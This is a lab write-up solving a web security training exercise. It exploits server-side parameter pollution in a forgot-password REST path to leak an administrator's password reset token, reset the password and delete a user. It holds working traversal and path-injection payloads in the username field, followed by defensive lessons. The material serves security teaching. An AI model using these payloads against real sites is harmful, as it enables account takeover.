# Lab: Exploiting server-side parameter pollution in a REST URL

- **Lab Name:** Exploiting server-side parameter pollution in a REST URL
- **Vulnerability Type:** API Testing — server-side parameter pollution (SSP) in a REST URL path
- **Difficulty:** Practitioner
- **Status:** SOLVED 28 Nov 2026 (banner verified)
- **Instance:** https://0aab00950353e32081c6029500c900c4.web-security-academy.net/
- **Endpoint:** `POST /forgot-password` → internal API `/api/internal/v1/users/{username}/field/{field}`

## Solution

1. Trigger a password reset for `administrator`. The browser sends `POST /forgot-password` (form-urlencoded, `username` + `csrf` from the page) and the page's `/static/js/forgotPassword.js` shows the reset endpoint uses a `passwordResetToken` parameter.
2. The server places the `username` value into the *path* of a server-side request without escaping. Probe it:
   - `username=administrator%23` → `Invalid route` (the `#` fragment truncated trailing path data; the message also mentions an API definition)
   - `username=administrator%3F` → `Invalid route` (the `?` truncated the path at the query string)
   - `username=./administrator` → original response (same path, so the input is in the path)
   - `username=../administrator` → `Invalid route` (path traversal reached an invalid route)
3. Navigate to the API definition with `../` sequences: `username=../../../../openapi.json%23` returns an error naming the endpoint `/api/internal/v1/users/{username}/field/{field}` — the path contains a `field` parameter.
4. Use the endpoint structure. `username=administrator/field/foo%23` → error (only the `email` field is supported by the app's default API version). `username=administrator/field/email%23` → original response (valid field). Then change the version and field to get the token:
   ```
   POST /forgot-password
   Content-Type: application/x-www-form-urlencoded
   username=../../v1/users/administrator/field/passwordResetToken%23&csrf=<page csrf token>
   ```
   Response: `{"type":"passwordResetToken","result":"t781m9lwm3ytbzl3giwi7u1jqxeltpo7"}` — the administrator's password reset token. (The `passwordResetToken` field is only supported by API version `v1`, hence the `../../v1/` prefix.)
5. Open `GET /forgot-password?passwordResetToken=<token>` and submit the form (csrf + `passwordResetToken` field + `new-password-1` / `new-password-2`). **Two gotchas:** the form's hidden `passwordResetToken` field is empty in the HTML — fill it from the action URL's query string, otherwise `400 "Invalid token"`; and do NOT fill every field whose name contains "password" — the token field itself is named `passwordResetToken` and overwriting it with the new password is exactly what broke the first attempt. Also the `POST /forgot-password` itself needs the page's `csrf` token (`400 "Missing parameter 'csrf'"` without it).
6. Log in as `administrator` with the new password, open `/admin` and delete carlos (`GET /admin/delete?username=carlos`) — banner verified.

## Practical Explanation

The forgot-password handler concatenates the username into a server-side REST URL path. Because `#`, `?` and `/` are not encoded, the attacker controls the path itself: `../` sequences walk out of the intended route, `openapi.json` leaks the API definition, and the discovered `/users/{username}/field/{field}` endpoint lets the attacker ask for any user field — including `passwordResetToken`. It is the same root cause as the query-string lab (Lab 2), but in the path instead of the query string.

## Lessons Learned

- Never build a server-side URL path by concatenating raw user input. URL-encode path segments, and validate them against an allowlist (e.g. a username regex) before use.
- `openapi.json` (or any API definition) reachable from an internal API is a roadmap for the attacker — keep definitions out of production paths, or at least out of error messages.
- Internal APIs must not expose sensitive fields (`passwordResetToken`) to a forgot-password flow that only needs an email address.
- Debugging note: when a form field's name contains the word "password" (like `passwordResetToken`), a blanket "fill all password fields" step will overwrite the token — fill only the `new-password-*` fields.
